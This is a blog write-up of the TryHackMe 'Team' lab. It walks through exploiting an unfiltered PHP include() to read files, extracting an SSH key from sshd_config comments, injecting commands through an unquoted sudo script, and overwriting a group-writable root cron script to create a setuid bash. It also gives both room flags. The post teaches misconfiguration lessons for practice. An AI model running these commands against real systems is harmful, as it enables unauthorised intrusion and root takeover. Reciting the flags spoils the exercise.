---
title: "TryHackMe Team: LFI Key Disclosure to a Writable Cron Root"
date: 2026-12-31T10:08:00+05:30
lastmod: 2026-12-31T10:08:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-team/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - boot2root
  - LFI
  - Local File Inclusion
  - SSH
  - sudo
  - command injection
  - cron
  - privilege escalation
  - Linux

draft: false
description: "Team TryHackMe boot2root: a dev subdomain LFI leaks an SSH key hidden in sshd_config, a sudo command injection pivots users, then a writable cron script gives root."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|Team |![Team room icon](https://cdn-images.tryhackme.com/room-icons/e8171ef71802f0f254bd38ffb0beff4b.png)|

Team is an easy boot2root by dalemazza, and it is a clean teaching box for the "read-only bug to full shell" idea. Nothing here is a memory-corruption exploit or a public CVE. Every step is a configuration mistake: a vhost you have to discover, an `include()` with no filtering, a private key pasted into a comment, a `sudo` rule that runs your typed input, and a backup script that root runs on a timer but anyone in a group can edit. If you like these Linux chains, the [Smag Grotto writeup](/post/thm-room-smaggrotto/) and the harder [Year of the Jellyfish writeup](/post/thm-room-yearofthejellyfish/) are good companions.

Two flags to collect: **user.txt** and **root.txt**, both in the standard `THM{...}` shape.

## Recon: three ports and a hostname hint

A full TCP scan from the AttackBox shows only FTP, SSH, and HTTP. The Apache default page is the first clue: its title tells you to add a hostname, and `robots.txt` leaks a username.

```
  nmap -Pn -p21,22,80 -sV 10.49.155.71
  21/tcp open  ftp     vsftpd 3.0.5
  22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
  80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))

  curl -s http://10.49.155.71/ | grep -i "add 'team"
  add 'team.thm' to your hosts!

  curl -s http://team.thm/robots.txt
  dale
```

![nmap finds FTP, SSH and HTTP; the Apache page asks for the team.thm host entry and robots.txt leaks the user dale](/img/thm-team/01-recon.png)

So `dale` is a real user, and anonymous FTP is closed (`530 Login incorrect`), so the login is not free yet. Add both the apex and a `dev` guess to your hosts file and move to the web:

```
  echo '10.49.155.71 team.thm dev.team.thm' >> /etc/hosts
```

## A dev subdomain and a bare include()

`team.thm` is a static template site, but `dev.team.thm` answers too and announces itself as "UNDER DEVELOPMENT". Its one link points at `script.php?page=teamshare.php`, and a `page=` parameter that pulls a filename is the classic Local File Inclusion shape. Reading the source through the PHP filter wrapper confirms the worst version of it:

```
  curl -s "http://dev.team.thm/script.php?page=php://filter/convert.base64-encode/resource=script.php" | tail -1 | base64 -d
  <?php
     $file = $_GET['page'];
     if(isset($file)){ include("$file"); }
     else { include("teamshare.php"); }
  ?>
```

No path checks, no suffix, no allowlist. `include()` will pull any file the web user can read, by absolute path or traversal. `/etc/passwd` confirms the users behind the box:

```
  curl -s "http://dev.team.thm/script.php?page=/etc/passwd" | grep "sh$"
  dale:x:1000:1000:anon,,,:/home/dale:/bin/bash
  gyles:x:1001:1001::/home/gyles:/bin/bash
  ftpuser:x:1002:1002::/home/ftpuser:/bin/sh
```

## The SSH key hidden in sshd_config

The obvious next move, reading `/home/dale/.ssh/id_rsa`, returns nothing: that file is `0600` and the web user cannot read it. This is where the room's hint about "this room's picture" and a URL parameter points you back at the config files the web user *can* read. The private key is not in `.ssh` at all. It was pasted into the bottom of `/etc/ssh/sshd_config` as a block of `#` comments, right after a custom `AllowUsers` line.

```
  curl -s "http://dev.team.thm/script.php?page=/etc/ssh/sshd_config" | grep -nE 'AllowUsers|BEGIN OPENSSH|KEY-----'
  126:AllowUsers dale gyles root ubuntu
  131:#-----BEGIN OPENSSH PRIVATE KEY-----
  168:#-----END OPENSSH PRIVATE KEY-----
```

![The LFI reads /etc/passwd for the user list, and sshd_config holds a commented-out OpenSSH private key](/img/thm-team/02-lfi.png)

Carve the block out, strip the leading `#` from every line, fix the permissions, and it is dale's login key. That lands the first flag, and `sudo -l` immediately shows the pivot.

```
  curl -s "http://dev.team.thm/script.php?page=/etc/ssh/sshd_config" | sed -n '/BEGIN/,/END/p' | sed 's/^#//' > dale.key
  chmod 600 dale.key
  ssh -i dale.key dale@team.thm
```

![The commented key becomes dale.key, logs in over SSH for user.txt, and sudo -l shows dale may run gyles' admin_checks](/img/thm-team/03-foothold.png)

**user.txt is `THM{6Y0TXHz7c2d}`.** The `sudo` rule is the next door: `(gyles) NOPASSWD: /home/gyles/admin_checks`.

{{< ad >}}

## dale to gyles: a sudo script that runs your input

`admin_checks` is a backup helper, and it is readable. Two lines decide everything: it reads a string from you and then runs it as a command with no quoting and no validation.

```
  read -p "Enter 'date' to timestamp the file: " error
  printf "The Date is "
  $error 2>/dev/null
```

`$error` is expanded unquoted, so whatever you type becomes the command. Because dale may run this as gyles, anything you feed it runs as gyles. Driving the prompts non-interactively over SSH, the second answer is a short script that drops an authorized key into gyles' home:

```
  printf 'anything\nbash /tmp/x.sh\n' | sudo -u gyles /home/gyles/admin_checks
  #   /tmp/x.sh appends an SSH public key to /home/gyles/.ssh/authorized_keys
```

Log back in as gyles with that key. gyles is a member of the `admin` group, which turns out to be the whole game.

## gyles to root: a world-writable backup in root's cron

There is no custom entry in `/etc/crontab`, so the automated job the room hints at belongs to root's own crontab. You can still see its target by looking for things the `admin` and `editors` groups own. `/opt/admin_stuff/script.sh` says it plainly in a comment, and it calls two backup scripts by absolute path:

```
  #I have set a cronjob to run this script every minute
  $main_site   # /usr/local/bin/main_backup.sh
  $dev_site    # /usr/local/sbin/dev_backup.sh
```

`script.sh` itself is root-owned and not writable. But look at the permissions on what it calls:

```
  -rwxrwxr-x 1 root admin 65 /usr/local/bin/main_backup.sh
```

That script is owned `root:admin` and is **group-writable**, and gyles is in `admin`. Root runs it every minute. Overwrite it with a payload, wait one minute, and the payload runs as root. A setuid copy of bash is the simplest proof:

```
  printf '#!/bin/bash\ncp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash\n' > /usr/local/bin/main_backup.sh
  # one minute later:
  /tmp/rootbash -p -c 'id; cat /root/root.txt'
```

![admin_checks runs typed input as gyles, main_backup.sh is group-admin writable in root's cron, and the setuid bash reads root.txt](/img/thm-team/04-root.png)

The `euid=0(root)` line and the flag confirm it. **root.txt is `THM{fhqbznavfonq}`.** Restore `main_backup.sh` to its original one-line `cp` afterwards so the cron stops re-running your payload.

## Why this chain matters

Two takeaways worth carrying off this box:

- **An LFI is a read of anything the web user can read, which includes config files, not just the obvious secrets.** The private key was not in `.ssh`; it was in `sshd_config`. When a direct read of a credential fails on permissions, pivot to the files the web process owns or can read: Apache vhosts, `sshd_config`, app source through `php://filter`. Secrets end up pasted into config comments more often than anyone admits.
- **A root job is only as safe as the weakest file it touches.** `script.sh` was locked down, but it called a script that was group-writable. Unix privilege here comes from the whole call chain and from group membership, not from the one file you happened to inspect. The same logic applies to any scheduled task that sources a config, calls a helper, or relies on `PATH`.

## Room summary

| Stage | Weakness | Result |
|---|---|---|
| Recon | Apache hint plus `robots.txt` | host `team.thm`, user `dale`, vhost `dev` |
| Web | `include($_GET['page'])` with no checks | arbitrary file read (LFI) |
| Foothold | SSH private key pasted into `sshd_config` comments | SSH as dale, **user.txt** |
| Pivot | `sudo` script runs unquoted user input | command execution as gyles |
| Root | group-writable script in root's per-minute cron | setuid root bash, **root.txt** |

## Wrap-up

Team is a tidy reminder that configuration beats exploits on a lot of real targets. The box never asks you to pop a service; it asks you to read what the admin left behind and to follow a call chain until a weak link shows up. Discover the vhost, abuse a careless `include()`, lift a key from a comment, ride a sloppy `sudo` rule across users, and finish on a backup script that root runs but a group can rewrite.

Room solved 100%: 2 tasks, 2 answers.
